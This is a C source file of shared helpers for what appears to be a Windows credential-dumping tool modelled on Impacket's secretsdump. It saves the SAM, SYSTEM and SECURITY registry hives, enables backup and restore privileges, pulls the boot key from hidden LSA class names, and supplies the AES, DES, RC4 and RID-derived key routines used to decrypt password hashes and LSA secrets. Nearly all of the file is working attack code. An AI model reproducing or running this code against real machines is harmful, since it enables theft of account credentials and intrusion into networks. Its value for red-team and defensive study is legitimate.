/*
 * common.c
 * Implementations of all shared helpers.
 */

#include "common.h"

 // ─── BCrypt globals ───────────────────────────────────────────────────────────
static BCRYPT_ALG_HANDLE g_Aes = NULL;
static BCRYPT_ALG_HANDLE g_Des = NULL;
static BCRYPT_ALG_HANDLE g_Md5 = NULL;
static BCRYPT_ALG_HANDLE g_Sha256 = NULL;

BOOL CryptoInit(void) {
    NTSTATUS s;
    s = BCryptOpenAlgorithmProvider(&g_Aes, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("AES provider: 0x%lX", s); return FALSE; }
    BCryptSetProperty(g_Aes, BCRYPT_CHAINING_MODE,
        (PBYTE)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);

    s = BCryptOpenAlgorithmProvider(&g_Des, BCRYPT_DES_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("DES provider: 0x%lX", s); return FALSE; }
    BCryptSetProperty(g_Des, BCRYPT_CHAINING_MODE,
        (PBYTE)BCRYPT_CHAIN_MODE_ECB, sizeof(BCRYPT_CHAIN_MODE_ECB), 0);

    s = BCryptOpenAlgorithmProvider(&g_Md5, BCRYPT_MD5_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("MD5 provider: 0x%lX", s); return FALSE; }

    s = BCryptOpenAlgorithmProvider(&g_Sha256, BCRYPT_SHA256_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("SHA256 provider: 0x%lX", s); return FALSE; }

    LOG_OK("Crypto ready");
    return TRUE;
}

VOID CryptoCleanup(void) {
    if (g_Aes) { BCryptCloseAlgorithmProvider(g_Aes, 0);    g_Aes = NULL; }
    if (g_Des) { BCryptCloseAlgorithmProvider(g_Des, 0);    g_Des = NULL; }
    if (g_Md5) { BCryptCloseAlgorithmProvider(g_Md5, 0);    g_Md5 = NULL; }
    if (g_Sha256) { BCryptCloseAlgorithmProvider(g_Sha256, 0); g_Sha256 = NULL; }
}

// ─── AES-CBC ──────────────────────────────────────────────────────────────────
BOOL AesDecrypt(BYTE* key, DWORD kLen, BYTE* iv, DWORD ivLen,
    BYTE* data, DWORD dLen, BYTE* out, DWORD* outLen) {
    BCRYPT_KEY_HANDLE hk = NULL;
    BOOL ok = FALSE;
    NTSTATUS s = BCryptGenerateSymmetricKey(g_Aes, &hk, NULL, 0, key, kLen, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("AES keygen: 0x%lX", s); return FALSE; }
    BYTE ivbuf[16] = { 0 };
    memcpy(ivbuf, iv, ivLen < 16 ? ivLen : 16);
    s = BCryptDecrypt(hk, data, dLen, NULL, ivbuf, 16, out, dLen, outLen, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("AES decrypt: 0x%lX", s); goto done; }
    ok = TRUE;
done:
    if (hk) BCryptDestroyKey(hk);
    return ok;
}

// Per-block AES with zero IV - matches Impacket's __decryptLSA pattern
BOOL AesDecryptImpacket(BYTE* key, DWORD kLen, BYTE* data, DWORD dLen, BYTE* out) {
    for (DWORD off = 0; off < dLen; off += 16) {
        BYTE blk[16] = { 0 }, ob[16] = { 0 }, ziv[16] = { 0 };
        DWORD bsz = (off + 16 <= dLen) ? 16 : dLen - off;
        DWORD outLen = 0;
        memcpy(blk, data + off, bsz);
        if (!AesDecrypt(key, kLen, ziv, 16, blk, 16, ob, &outLen)) return FALSE;
        memcpy(out + off, ob, bsz);
    }
    return TRUE;
}

// ─── DES-ECB (single 8-byte block) ────────────────────────────────────────────
BOOL DesDecrypt(BYTE* key8, BYTE* data8, BYTE* out8) {
    BCRYPT_KEY_HANDLE hk = NULL;
    DWORD outLen = 0;
    BOOL ok = FALSE;
    NTSTATUS s = BCryptGenerateSymmetricKey(g_Des, &hk, NULL, 0, key8, 8, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("DES keygen: 0x%lX", s); return FALSE; }
    s = BCryptDecrypt(hk, data8, 8, NULL, NULL, 0, out8, 8, &outLen, 0);
    if (!BCRYPT_SUCCESS(s)) { LOG_ERR("DES decrypt: 0x%lX", s); goto done; }
    ok = TRUE;
done:
    if (hk) BCryptDestroyKey(hk);
    return ok;
}

// ─── MD5 ──────────────────────────────────────────────────────────────────────
BOOL Md5Hash(BYTE* data, DWORD len, BYTE out[16]) {
    BCRYPT_HASH_HANDLE h = NULL;
    NTSTATUS s = BCryptCreateHash(g_Md5, &h, NULL, 0, NULL, 0, 0);
    if (!BCRYPT_SUCCESS(s)) return FALSE;
    BCryptHashData(h, data, len, 0);
    s = BCryptFinishHash(h, out, 16, 0);
    BCryptDestroyHash(h);
    return BCRYPT_SUCCESS(s);
}

// ─── SHA256 with 1000x salt (Impacket LSA key derivation) ─────────────────────
BOOL Sha256Iter(BYTE* key, DWORD kLen, BYTE* salt, DWORD sLen, BYTE out[32]) {
    BCRYPT_HASH_HANDLE h = NULL;
    NTSTATUS s = BCryptCreateHash(g_Sha256, &h, NULL, 0, NULL, 0, 0);
    if (!BCRYPT_SUCCESS(s)) return FALSE;
    BCryptHashData(h, key, kLen, 0);
    for (int i = 0; i < 1000; i++) BCryptHashData(h, salt, sLen, 0);
    s = BCryptFinishHash(h, out, 32, 0);
    BCryptDestroyHash(h);
    return BCRYPT_SUCCESS(s);
}

// ─── RC4 (in-place) ───────────────────────────────────────────────────────────
VOID Rc4(BYTE* key, DWORD kLen, BYTE* data, DWORD dLen) {
    BYTE s[256], tmp; DWORD i, j = 0;
    for (i = 0; i < 256; i++) s[i] = (BYTE)i;
    for (i = 0; i < 256; i++) {
        j = (j + s[i] + key[i % kLen]) % 256;
        tmp = s[i]; s[i] = s[j]; s[j] = tmp;
    }
    i = 0; j = 0;
    for (DWORD k = 0; k < dLen; k++) {
        i = (i + 1) % 256; j = (j + s[i]) % 256;
        tmp = s[i]; s[i] = s[j]; s[j] = tmp;
        data[k] ^= s[(s[i] + s[j]) % 256];
    }
}

// ─── DES key derivation from RID ──────────────────────────────────────────────
#define EXP(src,dst) \
    (dst)[0]= (src)[0]>>1; \
    (dst)[1]=(((src)[0]&1)<<6)|((src)[1]>>2); \
    (dst)[2]=(((src)[1]&3)<<5)|((src)[2]>>3); \
    (dst)[3]=(((src)[2]&7)<<4)|((src)[3]>>4); \
    (dst)[4]=(((src)[3]&15)<<3)|((src)[4]>>5); \
    (dst)[5]=(((src)[4]&31)<<2)|((src)[5]>>6); \
    (dst)[6]=(((src)[5]&63)<<1)|((src)[6]>>7); \
    (dst)[7]= (src)[6]&127; \
    for(int _i=0;_i<8;_i++)(dst)[_i]<<=1;

VOID DeriveDesKeys(DWORD rid, BYTE k1[8], BYTE k2[8]) {
    BYTE b0 = (BYTE)rid, b1 = (BYTE)(rid >> 8), b2 = (BYTE)(rid >> 16), b3 = (BYTE)(rid >> 24);
    BYTE r1[7] = { b0,b1,b2,b3,b0,b1,b2 };
    BYTE r2[7] = { b3,b0,b1,b2,b3,b0,b1 };
    EXP(r1, k1); EXP(r2, k2);
}
#undef EXP

// ─── Privileges ───────────────────────────────────────────────────────────────
BOOL IsElevated(void) {
    HANDLE h = NULL; TOKEN_ELEVATION e = { 0 }; DWORD sz = sizeof(e);
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h);
    GetTokenInformation(h, TokenElevation, &e, sz, &sz);
    CloseHandle(h);
    return e.TokenIsElevated;
}

BOOL EnablePrivilege(LPCSTR name) {
    HANDLE h = NULL; TOKEN_PRIVILEGES tp = { 0 }; LUID luid = { 0 };
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &h)) return FALSE;
    if (!LookupPrivilegeValueA(NULL, name, &luid)) { CloseHandle(h); return FALSE; }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(h, FALSE, &tp, sizeof(tp), NULL, NULL);
    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED) {
        LOG_ERR("Privilege not held: %s", name); CloseHandle(h); return FALSE;
    }
    LOG_OK("Enabled: %s", name);
    CloseHandle(h); return TRUE;
}

BOOL EnableCredPrivileges(void) {
    return EnablePrivilege("SeBackupPrivilege")
        && EnablePrivilege("SeSecurityPrivilege")
        && EnablePrivilege("SeRestorePrivilege");
}

VOID PrintAllPrivileges(void) {
    HANDLE h = NULL; DWORD needed = 0;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h);
    GetTokenInformation(h, TokenPrivileges, NULL, 0, &needed);
    TOKEN_PRIVILEGES* tp = (TOKEN_PRIVILEGES*)malloc(needed);
    GetTokenInformation(h, TokenPrivileges, tp, needed, &needed);
    printf("%-44s  State\n", "Privilege");
    printf("%-44s  -----\n", "---------");
    for (DWORD i = 0; i < tp->PrivilegeCount; i++) {
        CHAR nm[256] = { 0 }; DWORD nl = sizeof(nm);
        LookupPrivilegeNameA(NULL, &tp->Privileges[i].Luid, nm, &nl);
        DWORD a = tp->Privileges[i].Attributes;
        const char* st = (a & SE_PRIVILEGE_ENABLED) ? "Enabled" :
            (a & SE_PRIVILEGE_REMOVED) ? "Removed" : "Disabled";
        printf("%-44s  %s\n", nm, st);
    }
    free(tp); CloseHandle(h);
}

// ─── Hive operations ──────────────────────────────────────────────────────────
BOOL DumpAllHives(void) {
    static const char* hv[3] = { "SAM",      "SYSTEM",      "SECURITY" };
    static const char* fl[3] = { HIVE_SAM,   HIVE_SYSTEM,   HIVE_SECURITY };
    DeleteHiveFiles();
    for (int i = 0; i < 3; i++) {
        HKEY hk = NULL;
        LONG r = RegOpenKeyExA(HKEY_LOCAL_MACHINE, hv[i],
            REG_OPTION_BACKUP_RESTORE, KEY_READ, &hk);
        if (r != ERROR_SUCCESS) { LOG_ERR("Open %s: %ld", hv[i], r); return FALSE; }
        r = RegSaveKeyA(hk, fl[i], NULL);
        RegCloseKey(hk);
        if (r != ERROR_SUCCESS) { LOG_ERR("Save %s: %ld", fl[i], r); return FALSE; }
        LOG_OK("Saved %s", fl[i]);
    }
    return TRUE;
}

BOOL HiveLoad(LPCSTR file, LPCSTR key) {
    RegUnLoadKeyA(HKEY_LOCAL_MACHINE, key);
    RegDeleteKeyA(HKEY_LOCAL_MACHINE, key);
    LONG r = RegLoadKeyA(HKEY_LOCAL_MACHINE, key, file);
    if (r != ERROR_SUCCESS) { LOG_ERR("Load %s -> HKLM\\%s: %ld", file, key, r); return FALSE; }
    LOG_OK("Loaded %s -> HKLM\\%s", file, key);
    return TRUE;
}

BOOL HiveUnload(LPCSTR key) {
    LONG r = RegUnLoadKeyA(HKEY_LOCAL_MACHINE, key);
    if (r != ERROR_SUCCESS) { LOG_ERR("Unload HKLM\\%s: %ld", key, r); return FALSE; }
    LOG_OK("Unloaded HKLM\\%s", key);
    return TRUE;
}

VOID DeleteHiveFiles(void) {
    DeleteFileA(HIVE_SAM);
    DeleteFileA(HIVE_SYSTEM);
    DeleteFileA(HIVE_SECURITY);
}

// ─── Registry value reading ───────────────────────────────────────────────────
BOOL ReadRegValue(HKEY hKey, LPCSTR name, BYTE** out, DWORD* outLen) {
    DWORD needed = 0, type = 0;
    LONG r = RegQueryValueExA(hKey, name, NULL, &type, NULL, &needed);
    if ((r != ERROR_SUCCESS && r != ERROR_MORE_DATA) || needed == 0) return FALSE;
    *out = (BYTE*)malloc(needed);
    if (!*out) return FALSE;
    r = RegQueryValueExA(hKey, name, NULL, &type, *out, &needed);
    if (r != ERROR_SUCCESS) { free(*out); *out = NULL; return FALSE; }
    *outLen = needed;
    return TRUE;
}

// ─── Active control set ───────────────────────────────────────────────────────
BOOL GetActiveControlSet(CHAR* pathOut, DWORD size) {
    HKEY h = NULL; DWORD cur = 0, ds = sizeof(DWORD);
    LONG r = RegOpenKeyExA(HKEY_LOCAL_MACHINE, TK_SYSTEM "\\Select", 0, KEY_READ, &h);
    if (r == ERROR_SUCCESS) {
        RegQueryValueExA(h, "Current", NULL, NULL, (BYTE*)&cur, &ds);
        RegCloseKey(h);
    }
    if (cur == 0) cur = 1;
    LOG_OK("ControlSet: %03lu", cur);
    sprintf_s(pathOut, size, TK_SYSTEM "\\ControlSet%03lu\\Control\\Lsa", cur);
    return TRUE;
}

// ─── Bootkey extraction ───────────────────────────────────────────────────────
BOOL ExtractBootkey(BYTE bootkey[16]) {
    static const char* sub[4] = { "JD","Skew1","GBG","Data" };
    static const BYTE perm[16] = { 8,5,4,2,11,9,13,3,0,6,1,12,14,10,15,7 };
    HKEY hLsa = NULL, hSub = NULL;
    BYTE raw[16] = { 0 };
    BOOL ok = FALSE;

    if (!HiveLoad(HIVE_SYSTEM, TK_SYSTEM)) return FALSE;

    CHAR lsaPath[256] = { 0 };
    GetActiveControlSet(lsaPath, sizeof(lsaPath));

    LONG r = RegOpenKeyExA(HKEY_LOCAL_MACHINE, lsaPath, 0, KEY_READ, &hLsa);
    if (r != ERROR_SUCCESS) { LOG_ERR("Open LSA key: %ld", r); goto done; }

    for (int i = 0; i < 4; i++) {
        r = RegOpenKeyExA(hLsa, sub[i], 0, KEY_READ, &hSub);
        if (r != ERROR_SUCCESS) { LOG_ERR("Open %s: %ld", sub[i], r); goto done; }
        CHAR cls[256] = { 0 }; DWORD clsLen = sizeof(cls);
        RegQueryInfoKeyA(hSub, cls, &clsLen, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        RegCloseKey(hSub); hSub = NULL;
        LOG_OK("%s: %s", sub[i], cls);
        for (DWORD j = 0; j < 4; j++) {
            CHAR hex[3] = { cls[j * 2], cls[j * 2 + 1], 0 };
            raw[i * 4 + j] = (BYTE)strtoul(hex, NULL, 16);
        }
    }
    for (int i = 0; i < 16; i++) bootkey[i] = raw[perm[i]];
    printf("[+] Bootkey: "); PrintHex(bootkey, 16);
    ok = TRUE;
done:
    if (hSub) RegCloseKey(hSub);
    if (hLsa) RegCloseKey(hLsa);
    HiveUnload(TK_SYSTEM);
    return ok;
}